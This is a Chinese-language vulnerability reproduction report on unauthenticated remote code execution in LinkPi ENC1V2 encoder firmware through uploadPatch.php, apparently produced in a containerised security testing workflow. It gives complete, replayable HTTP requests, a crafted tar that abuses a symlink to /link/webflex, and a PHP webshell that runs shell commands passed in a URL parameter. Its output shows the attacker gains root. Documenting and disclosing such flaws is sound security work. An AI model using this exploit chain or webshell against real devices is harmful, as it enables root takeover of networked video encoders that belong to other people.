# VULN-uploadpatch-tar-symlink-rce —— LinkPi ENC1V2 20260930 `uploadPatch.php` 未认证 tar 符号链接穿越任意文件写（写 webroot 得 root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1V2（HiSilicon HI3520DV400，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:44b3da35ba36551abd368365f5a1f87cfd0c1159f97190ac72db9c8a146b5343`）
- 组件：`/link/webflex/link/upd/uploadPatch.php` + BusyBox tar 1.20.2
- 根因：
  - `uploadPatch.php` 无 `session.php` 鉴权；把分片上传拼成 `/link/update/update.tar`，md5 自洽（`fileMd5` 由客户端提交）后执行 `tar xf '/link/update/update.tar' link/config/hardware.json allow.json -C /tmp/ 2>/dev/null`。
  - vendor BusyBox v1.20.2 tar 允许归档里的 `allow.json` 是符号链接；后续成员 `allow.json/<probe>.php` 顺着该符号链接写出 `/tmp/`。`allow.json` 指向 `/link/webflex` 即把 PHP 写进 nginx webroot（php-fpm 以 `-R` root 运行）。
  - 末尾机型/版本校验被绕过：`/tmp/allow.json` 是目录，`file_get_contents()` 返回 false → `json_decode()` 为 null → `(int)null = 0` 不大于当前版本，校验通过。
- 触发：未认证 multipart `POST /link/upd/uploadPatch.php`，字段 `chunkCount=1&chunkIndex=0&chunkSize=<n>&fileSize=<n>&fileMd5=<md5>`、`fileBlob=@update.tar`；tar 内容 `allow.json`（symlink → `/link/webflex`）+ `allow.json/up_<hex>.php`。
- 可观察现象（实测）：
  - 对照：未登录 `GET /dashboard.php` → 302；触发前 `GET /up_<hex>.php` → 404。
  - 触发：上传返回 `{"success":true,"done":true,"upload":"0","file":"\/link\/update\/update.tar",...}`。
  - 读回：`GET /up_<hex>.php?c=id` → 200，`UPPATCH_<marker>|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)`。
- 证据：`evidence/VULN-uploadpatch-tar-symlink-rce.pcap`（50 帧，sha256 `388a6f2adee30e1a1e28ce905326a9b6a7d81b63486629408600872ad7afc6c9`）、`poc/VULN-uploadpatch-tar-symlink-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。`/link/update` 存在（0777），`/link/webflex` 可写，php-fpm 为 root，vendor BusyBox tar 1.20.2 随 rootfs 提供。
- 触发条件：访问 Web 端口 80；`uploadPatch.php` 在 web root 下，nginx `location ~\.php$` 可达。不依赖会话、不依赖 `$_FILES` 的文件名扩展名（tar 为 `update.tar`）。
- 不依赖设备重启。另有一条「按设计」的升级链：上传任意 `update.tar` 后重启，`/link/shell/update.sh` 会 `tar -xof /link/update/update.tar -C /` 且不验签（见 `VULN-update-unsigned-tar-runonce-rce`）。
- ENC1V2 与 ENC1 的 rootfs 除 9 个配置/数据文件外逐字节一致（BusyBox 同为 1.20.2），故同 ENC1 该条成立；ENC1V3（BusyBox 1.31.1）与 AHD01（1.34.1）拒绝 symlink 而 FAIL。
- 与已交付条目的关系：与 `VULN-uploadres-traversal-rce`（`uploadRes.php` 的 `fileName` 路径穿越）、`VULN-uploadconf-tzselect-rce`（`uploadConf.php` zip + tzselect）是不同端点、不同根因；与 `VULN-relay-saveconfigfile-filewrite-rce` 同样不同端点。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc1v2-20260930.zip`（83,712,509 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3520D/rootfs/rootfs-enc1v2-20260930.zip`，
  Last-Modified 2026-10-10 07:38:28 GMT）
  - zip sha256：`c7f526e19e5e79cf2f6aaa89d0880142167c038af1cc20db609c8ba6eeb9bee3`
  - `rootfs.img`（UBI 镜像，101,842,944 字节，UBIFS 卷号 1277363997）sha256：`5dfff74026e447b14f2ad2fe21a65d1683413b1f10ee90a90ee37423bda15eed`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.img`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=304, files=1961, exec=829, links=1555；
    ubireader 在非 root 下提取为 0644）。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 / MINI / AHD01 20260930 逐字节一致；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 与 ENC1 20260930 的关系：整棵 rootfs 逐字节比对，**只有 9 处差异**，全是机型配置/数据：
    `link/config/config.json`、`link/config/default/{config,group,hardware}.json`、`link/config/fac`、
    `link/config/gpio.json`、`link/config/group.json`、`link/config/hardware.json`，
    以及仅 ENC1V2 才有的 `link/config/misc/remote/{remote,remods,remfea}.json`；
    `/link/bin`、`/link/shell`（app.sh/gpio.sh/init.sh）、`/link/webflex`、`/usr/nginx`、`/usr/php`、`/bin`
    与 ENC1 逐字节一致，芯片同为 HI3520DV400。
- **镜像**：`linkpi-enc1v2:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:44b3da35ba36551abd368365f5a1f87cfd0c1159f97190ac72db9c8a146b5343`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（uClibc，`/lib/ld-uClibc.so.0`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.20.2（uClibc），
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 机型配置：`group.json` `type`=ENC1V2；`hardware.json` `fac`=V2、`model`=ENC1V2、
     `function.button`=false、`function.remote`=true（ENC1 为 button=true / remote=false）；
     `config.json` 的 `output.ui`=false（ENC1 为 true）；`gpio.json` 多出若干 GPIO 条目；
     新增 `link/config/misc/remote/*.json`（遥控器按键映射）。`hardware.json` 的 `gpio` 段与 ENC1 相同
     （`type=himm`、`mux=himm 0x120F0104 0x0`）。
  2. 二进制/脚本/PHP 逐字节一致 → 20 条 VULN 根因原样存在；`service.json` 与 ENC1 相同
     （telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false）。
  3. 本轮 20 条 VULN 全部 PASS（无平台差异导致的 FAIL）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1v2_20260930 linkpi-enc1v2:20260930
PORT=$(docker port linkpi_enc1v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-uploadpatch-tar-symlink-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-uploadpatch-tar-symlink-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /up_51068442.php` | 404 |  |
| 30 | `POST /link/upd/uploadPatch.php` | 200 |  |
| 43 | `GET /up_51068442.php?c=id` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b3edeea07dbc06030df08ea7
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=f4a909809b06cb8645bf6f7c49cbc80c; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /up_<hex>.php` → 404

```http
GET /up_51068442.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b3edeea07dbc06030df08ea7
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：触发：未认证 `POST /link/upd/uploadPatch.php`（multipart，tar 里有 symlink `allow.json -> /link/webflex` + 目录成员 `allow.json/up_<hex>.php`）

```http
POST /link/upd/uploadPatch.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 10979
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vuln803b3bc23ee0417c80fe8cd93a8f34b8
X-Repro-Nonce: RV-b3edeea07dbc06030df08ea7
Connection: close

<body 构造（multipart/form-data，共 10 979 字节；各行为 CRLF 换行，<bnd> 即上面 Content-Type 里的 boundary 值）>
Content-Type: multipart/form-data; boundary=----vuln<bnd>

------vuln<bnd>
Content-Disposition: form-data; name="chunkCount"

1
------vuln<bnd>
Content-Disposition: form-data; name="chunkIndex"

0
------vuln<bnd>
Content-Disposition: form-data; name="chunkSize"

<tar 字节数>
------vuln<bnd>
Content-Disposition: form-data; name="fileSize"

<tar 字节数>
------vuln<bnd>
Content-Disposition: form-data; name="fileMd5"

<md5(tar)>
------vuln<bnd>
Content-Disposition: form-data; name="fileBlob"; filename="update.tar"
Content-Type: application/octet-stream

<update.tar：make_tar() 生成的 USTAR：
   成员 1  allow.json                 type=SYMLINK, linkname=/link/webflex, mode 0777
   成员 2  allow.json/up_<hex>.php    mode 0644，内容为 PHP
          <?php echo "<marker>|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|";
                 system($_GET["c"] ?? "id"); ?> >
------vuln<bnd>--
（完整原始 body 见抓包；tar 由 poc 的 make_tar() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"success":true,"done":true,"upload":"0","file":"\/link\/update\/update.tar","md5":"bd583f4d16f28e14f6427163a8eb97bb"}
```

### 第 4 步：读回：`GET /up_<hex>.php?c=id` → 200，`UPPATCH_<marker>|REMOTE=192.168.65.1|uid=0(root)`（BusyBox 1.20.2 允许 tar symlink；ENC1V3 1.31.1 / AHD01 1.34.1 拒绝 → 404）

```http
GET /up_51068442.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b3edeea07dbc06030df08ea7
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

UPPATCH_RV-b3edeea07dbc06030df08ea7_51068442|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)
```

## 5. 判定依据（证据）

- `evidence/VULN-uploadpatch-tar-symlink-rce.pcap`：**50 帧**；sha256 `388a6f2adee30e1a1e28ce905326a9b6a7d81b63486629408600872ad7afc6c9`
- nonce：`RV-b3edeea07dbc06030df08ea7`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57196`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (auth gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /up_51068442.php is 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /link/upd/uploadPatch.php accepted unauthenticated tar: HTTP 200 success=True upload='0' body[:160]='{"success":true,"done":true,"upload":"0","file":"\\/link\\/update\\/update.tar","md5":"bd583f4d16f28e14f6427163a8eb97bb"}'` |
| PASS | `readback: GET /up_51068442.php?c=id runs as root and echoes run marker: HTTP 200 body='UPPATCH_RV-b3edeea07dbc06030df08ea7_51068442/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: request reaches PHP from a non-loopback client: REMOTE_ADDR='192.168.65.1'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启后的 update.sh 链。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-uploadpatch-tar-symlink-rce.md`
